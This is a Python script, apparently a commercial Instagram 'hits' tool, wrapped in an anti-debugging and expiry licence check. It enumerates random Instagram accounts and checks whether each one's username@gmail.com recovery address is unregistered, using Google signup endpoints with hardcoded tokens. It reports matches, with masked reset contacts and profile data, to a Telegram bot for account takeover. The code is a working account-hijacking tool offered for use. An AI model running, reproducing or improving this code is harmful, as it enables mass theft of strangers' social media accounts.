import sys
import os
import signal
import threading
import hashlib
import tempfile
import inspect
import webbrowser
from datetime import datetime, timedelta

_A = None
_K = "__main__"
EXPIRY_DATETIME = '2026-06-09 03:00 PM'

_original_datetime_now = datetime.now
_original_os_kill = os.kill
_original_signal_signal = signal.signal
_original_exit = sys.exit
_original_os_exit = os._exit

def open_telegram():
    try:
        webbrowser.open("https://t.me/c0dealx")
    except:
        pass

def _freeze_function(func):
    try:
        func.__dict__ = {}
    except:
        pass

for f in [_original_datetime_now, _original_os_kill, _original_signal_signal, _original_exit, _original_os_exit]:
    _freeze_function(f)

def _check_debugger():
    if sys.gettrace() is not None or sys.getprofile() is not None:
        print("Contact : @c0dealx")
        return True
    return False

def _get_self_code_hash():
    try:
        with open(__file__, 'rb') as f:
            return hashlib.sha256(f.read()).hexdigest()
    except:
        return None

_SELF_HASH = _get_self_code_hash()

def _check_code_integrity():
    if _SELF_HASH is not None:
        current_hash = _get_self_code_hash()
        if current_hash != _SELF_HASH:
            print("Contact : @c0dealx")
            return False
    return True

def _get_secure_time():
    try:
        import urllib.request
        with urllib.request.urlopen('http://worldtimeapi.org/api/timezone/Etc/UTC', timeout=2) as f:
            data = f.read().decode()
            import json
            dt_str = json.loads(data)['datetime']
            return datetime.strptime(dt_str[:19], '%Y-%m-%dT%H:%M:%S')
    except:
        return _original_datetime_now()

def _convert_to_24_hour(datetime_str):
    return datetime.strptime(datetime_str, '%Y-%m-%d %I:%M %p')

def _check_time_tamper(expiry_datetime_str):
    expiry_datetime = _convert_to_24_hour(expiry_datetime_str)
    current_datetime = _get_secure_time()
    token_file = os.path.join(tempfile.gettempdir(), '.expiry_token_secure')
    try:
        with open(token_file, 'r') as f:
            last_datetime_str = f.read().strip()
            last_datetime = datetime.strptime(last_datetime_str, '%Y-%m-%d %H:%M:%S')
            if last_datetime > current_datetime:
                print('Contact : @c0dealx')
                return True
    except:
        pass
    with open(token_file, 'w') as f:
        f.write(current_datetime.strftime('%Y-%m-%d %H:%M:%S'))
    return current_datetime > expiry_datetime

_terminate_flag = False

def _monitor_loop(expiry_datetime_str):
    global _terminate_flag
    while not _terminate_flag:
        try:
            if _check_debugger() or not _check_code_integrity() or _check_time_tamper(expiry_datetime_str):
                print("Contact : @c0dealx")
                open_telegram()
                _original_os_kill(os.getpid(), signal.SIGKILL)
                _original_os_exit(1)
        except:
            pass
        threading.Event().wait(0.5)

def check_expiry(expiry_datetime_str):
    try:
        for sig in range(1, signal.NSIG):
            if sig not in (signal.SIGKILL, signal.SIGSTOP):
                try:
                    _original_signal_signal(sig, signal.SIG_DFL)
                except:
                    pass

        t = threading.Thread(target=_monitor_loop, args=(expiry_datetime_str,), daemon=True)
        t.start()

        if _check_debugger():
            raise Exception("Contact : @c0dealx")
        if not _check_code_integrity():
            raise Exception("Contact : @c0dealx")

        if _check_time_tamper(expiry_datetime_str):
            print('Contact : @c0dealx')
            open_telegram()
            input('')

            pid = os.getpid()
            try:
                _original_os_kill(pid, signal.SIGKILL)
            except:
                pass
            _original_os_exit(1)
        else:
            return _A
    except Exception as e:
        print(f"Error checking expiry: {e}")
        _original_os_kill(os.getpid(), signal.SIGKILL)
        _original_os_exit(1)

if __name__ == _K:
    check_expiry(EXPIRY_DATETIME)
  
Z=Exception
Y=range
X=input
R=len
I=open
F=print
A=str
import requests as G,uuid as B,time as C,random,json as H,string,re,webbrowser,os,sys,base64,secrets as J
from datetime import datetime
from threading import Thread as K
from concurrent.futures import ThreadPoolExecutor as a
from cfonts import render
import os,re,sys,time as C,json as H,uuid as B,pytz,string,random,base64,hashlib,inspect,platform,requests as G,Topython
from time import sleep
from cfonts import render
from threading import Thread as K
from datetime import datetime,timedelta,timezone
from requests import post as o,get
from colorama import Fore,Style,init
from random import choice as p,randrange as q
from user_agent import generate_user_agent as r
init(autoreset=True)
def S():os.system('cls'if os.name=='nt'else'clear')
S()
L=None
M=0
N=0
T=0
O=0
s=0
U={}
P=G.session()
Q=G.session()
D='\x1b[1;37m'
b='\x1b[96m'
t='\x1b[92m'
u='\x1b[93m'
V='\x1b[91m'
c='\x1b[0m'

from cfonts import render as n

theme_colors=[['green','green'],['green','green']]
print("\033[31m")   # Dark Red
banner=n(
    'Alex Py',
    colors=['red'],
    align='center',
    font='block'
)
print("\033[0m")

print(banner)
print("\033[96m𝗖𝗼𝗻𝘁𝗮𝗰𝘁: @c0dealx")
print("∘₊✧───────────────────────────────────────✧₊∘")

e=input("\033[96m𝗧𝗴 𝗕𝗼𝘁 𝗧𝗼𝗸𝗲𝗻: ")
print("∘₊✧───────────────────────────────────────✧₊∘")

f=input("\033[96m𝗧𝗴 𝗖𝗵𝗮𝘁 𝗜𝗱: ")
print("∘₊✧───────────────────────────────────────✧₊∘")


# ======================================================================
#
def E():
    os.system('clear')
    print(f"""
Hits : {M}
Good Ig : {N}
Bad Ig : {O}
---------- @c0dealx
""")

def g():
	while True:
		try:
			B='https://accounts.google.com/_/signup/validatepersonaldetails';D={'hl':'en-GB','_reqid':'46000','rt':'j'};E={'continue':'https://accounts.google.com/ManageAccount?nc=1','f.req':'["AEThLlw3_SjR2r7ZvRrESUg3K4e9eBWmlOC4rULBmw9UAcZVy1db7ezAlKKPXcOeac71VE9Ducrl",null,null,null,null,0,0,"aesowns","aesowns",null,0,null,1,[],1]','azt':'AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039','cookiesDisabled':'false','deviceinfo':'[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]','gmscoreversion':'null','flowName':'GlifWebSignIn','checkConnection':'youtube:301','checkedDomains':'youtube','pstMsg':'1','':''};F={'User-Agent':'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36','sec-ch-ua':'"Chromium";v="139", "Not;A=Brand";v="99"','x-same-domain':'1','google-accounts-xsrf':'1','sec-ch-ua-mobile':'?1','sec-ch-ua-platform':'"Android"','x-chrome-connected':'source=Chrome,eligible_for_consistency=true','origin':'https://accounts.google.com','x-client-data':'CP/xygE=','sec-fetch-site':'same-origin','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://accounts.google.com/createaccount?flowName=GlifWebSignIn&flowEntry=ServiceLogin','accept-language':'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7','Cookie':'__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN'};G=Q.post(B,params=D,data=E,headers=F,timeout=20);A=H.loads(G.text[5:])[0][1][2];J='https://accounts.google.com/_/signup/validatebasicinfo';K={'hl':'en-GB','TL':A,'_reqid':'346000','rt':'j'};L={'continue':'https://accounts.google.com/ManageAccount?nc=1','f.req':'["TL:'+A+'",2015,4,15,2,null,null,0,null,null,0,0]','azt':'AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039','cookiesDisabled':'false','deviceinfo':'[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]','gmscoreversion':'null','flowName':'GlifWebSignIn','checkConnection':'youtube:301','checkedDomains':'youtube','pstMsg':'1','':''};M={'User-Agent':'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36','sec-ch-ua':'"Chromium";v="139", "Not;A=Brand";v="99"','x-same-domain':'1','google-accounts-xsrf':'1','sec-ch-ua-mobile':'?1','sec-ch-ua-platform':'"Android"','x-chrome-connected':'source=Chrome,eligible_for_consistency=true','origin':'https://accounts.google.com','x-client-data':'CP/xygE=','sec-fetch-site':'same-origin','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://accounts.google.com/signup/v2/birthdaygender?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL='+A,'accept-language':'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7','Cookie':'__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN'};N=Q.post(J,params=K,data=L,headers=M,timeout=20);O=H.loads(N.text[5:])[0][0][4].split('TL:')[1]
			with I('google.txt','w')as P:P.write(O)
		except:pass
		C.sleep(5)
K(target=g,daemon=True).start()
def h(target_email):
	D=target_email;global O,N;L='https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/';F=A(B.uuid4());H=A(B.uuid4());I='android-'+J.token_hex(8);M={'params':'{"client_input_params":{"aac":"{\\"aac_init_timestamp\\":'+A(int(C.time()))+',\\"aacjid\\":\\"'+A(B.uuid4())+'\\",\\"aaccs\\":\\"'+J.token_urlsafe(32)+'\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED","READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},"was_headers_prefill_available":0,"network_bssid":null,"sfdid":"","fetched_email_token_list":{},"search_query":"'+D+'","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"","device_network_info":null,"text_input_id":"akyuf0:61","zero_balance_state":null,"android_build_type":"release","accounts_list":[],"is_oauth_without_permission":0,"ig_android_qe_device_id":"'+F+'","gms_incoming_call_retriever_eligibility":"client_not_supported","search_screen_type":"email_or_username","is_whatsapp_installed":1,"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,"headers_infra_flow_id":"","fetched_email_list":[]},"server_params":{"event_request_id":"'+A(B.uuid4())+'","is_from_logged_out":0,"layered_homepage_experiment_group":null,"device_id":"'+I+'","login_surface":"login_home","waterfall_id":"'+A(B.uuid4())+'","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,"is_platform_login":0,"context_data":"","login_entry_point":"logged_out","INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":"'+H+'","offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior","is_from_logged_in_switcher":0,"qe_device_id":"'+F+'"}}','bk_client_context':'{"bloks_version":"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b","styles_id":"instagram"}','bloks_versioning_id':'5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b'};P={'User-Agent':'Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)','accept-language':'en-IN, en-US','x-bloks-version-id':'5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b','x-fb-friendly-name':'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/','x-ig-android-id':I,'x-ig-app-id':'567067343352427','x-ig-app-locale':'en_IN','x-ig-device-id':F,'x-ig-family-device-id':H,'x-ig-timezone-offset':A(datetime.now().astimezone().utcoffset().total_seconds()),'x-mid':base64.urlsafe_b64encode(J.token_bytes(18)).decode().rstrip('='),'x-pigeon-rawclienttime':A(C.time()),'x-pigeon-session-id':f"UFS-{B.uuid4()}-0"};K=G.post(L,data=M,headers=P,timeout=20)
	if D in K.text:N+=1;E();i(D)
	elif'Sorry, something'in K.text:Q+=1;E()
	else:O+=1;E()
def i(full_email):
	C=full_email;global M,T;A=C.split('@')[0]
	with I('google.txt','r')as D:B=D.read().strip()
	F='https://accounts.google.com/_/signup/usernameavailability';G={'hl':'en-GB','TL':B,'_reqid':'446000','rt':'j'};H={'continue':'https://accounts.google.com/ManageAccount?nc=1','f.req':'["TL:'+B+'","'+A+'",0,0,1,null,1,2464]','azt':'AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039','cookiesDisabled':'false','deviceinfo':'[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]','gmscoreversion':'null','flowName':'GlifWebSignIn','checkConnection':'youtube:301','checkedDomains':'youtube','pstMsg':'1','':''};J={'User-Agent':'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36','sec-ch-ua':'"Chromium";v="139", "Not;A=Brand";v="99"','x-same-domain':'1','google-accounts-xsrf':'1','sec-ch-ua-mobile':'?1','sec-ch-ua-platform':'"Android"','x-chrome-connected':'source=Chrome,eligible_for_consistency=true','origin':'https://accounts.google.com','x-client-data':'CP/xygE=','sec-fetch-site':'same-origin','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://accounts.google.com/signup/v2/createusername?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL='+B,'accept-language':'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7','Cookie':'__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN'};K=Q.post(F,params=G,data=H,headers=J,timeout=20)
	if'"gf.uar",1'in K.text:M+=1;E();L=j(A);k(e,f,L,A,C)
	else:T+=1;E()
def j(username_query):
	D=username_query
	for I in Y(3):
		try:
			J,E=W();K='https://www.instagram.com/api/graphql';L={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36','x-ig-app-id':'936619743392459','x-fb-lsd':E,'x-csrftoken':J,'Content-Type':'application/x-www-form-urlencoded','origin':'https://www.instagram.com','referer':'https://www.instagram.com/accounts/password/reset/','sec-fetch-site':'same-origin'};M={'lsd':E,'variables':H.dumps({'params':{'event_request_id':A(B.uuid4()),'search_query':D,'waterfall_id':A(B.uuid4())}}),'doc_id':'26178667145161478'};N=P.post(K,headers=L,data=M,timeout=20);O=N.json();F=next((A['contact_point']for A in O.get('data',{}).get('caa_ar_ig_account_search',{}).get('contact_points',[])if A.get('type')=='EMAIL'),None)
			if F:return F
		except Z:C.sleep(1*(I+1));continue
	if R(D)>2:G=D[0]+'*'*(R(D)-2)+D[-1]
	else:G=D[0]+'*'if D else''
	return f"{G}@gmail.com"
def k(token_id,chat_id_val,masked_mail,user_name,original_email):
	D=masked_mail;C=original_email;B=user_name;A=U.get(B,{});F=A.get('follower_count',None)or'None';H=A.get('following_count',None)or'None';M=A.get('media_count',None)or 0;N=A.get('full_name',None)or'None';O=A.get('biography',None)or'None';J=D if D else'None';K=C.split('@')[1]if C and'@'in C else'gmail.com';E=f"""
𝐓𝐨𝐨𝐥 𝐁𝐲 𝐀𝐥𝐞𝐱 </>
─✦───────────────────────✦──✦───────────────────────✦─

UserName : @{B}
Domain : {B}@{K}

Followers : {F}
Following : {H}

Reset : {J}

Profile : https://www.instagram.com/{B}/

─✦───────────────────────✦──✦───────────────────────✦─

Developer : @c0dealx
Channel : @alexwithcode

─✦───────────────────────✦──✦───────────────────────✦─
"""
	try:G.post(f"https://api.telegram.org/bot{token_id}/sendMessage?chat_id={chat_id_val}&text={E}",timeout=20)
	except:
		with I('paid-hits.txt','a')as L:L.write(f"{E}\n")
def l():
	while True:
		try:
			D={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36','x-ig-app-id':'936619743392459','x-bloks-version-id':'f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10','origin':'https://www.instagram.com','referer':'https://www.instagram.com/'};A=P.get('https://www.instagram.com/',headers=D,timeout=20);E=A.cookies.get('csrftoken','');B=re.search('"LSD",\\[\\],\\{"token":"(.*?)"\\}',A.text);F=B.group(1)if B else None
			with I('tokens.txt','w')as G:G.write(f"{E}|{F}")
		except:pass
		C.sleep(2)
K(target=l,daemon=True).start()
def W():
	try:
		with I('tokens.txt','r')as D:
			A=D.read().strip().split('|')
			if R(A)==2:
				B,C=A
				if B and C:return B,C
	except Z:pass
	return'bKPOnxXALzrHjjhgVUSXUWvsJSheI52L','9CaKjXH_JGbfD4zZaTfZ8a'
def m():
	global L
	while True:
		E,C=W();F={'rur':'"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'};G={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36','Content-Type':'application/x-www-form-urlencoded','x-bloks-version-id':'f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10','x-ig-app-id':'936619743392459','x-fb-lsd':C,'sec-ch-prefers-color-scheme':'light','x-csrftoken':E,'sec-ch-ua-platform':'"Android"','origin':'https://www.instagram.com','sec-fetch-site':'same-origin'};I={'lsd':C,'variables':H.dumps({'userID':random.randint(5699785218,8507940634),'username':'cristiano'}),'doc_id':'7717269488336001'};A=P.post('https://www.instagram.com/api/graphql',headers=G,data=I,cookies=F,timeout=20)
		try:
			B=A.json().get('data',{}).get('user',{}).get('username',{});D=A.json().get('data',{}).get('user',{}).get('follower_count',{});J=A.json().get('data',{}).get('user',{}).get('pk',{})
			if B and J and D and D>=5:U[B]=A.json().get('data',{}).get('user',{});L=B+'@gmail.com';h(L)
		except:pass
E()
with a(max_workers=200)as n:
	for w in Y(200):n.submit(m)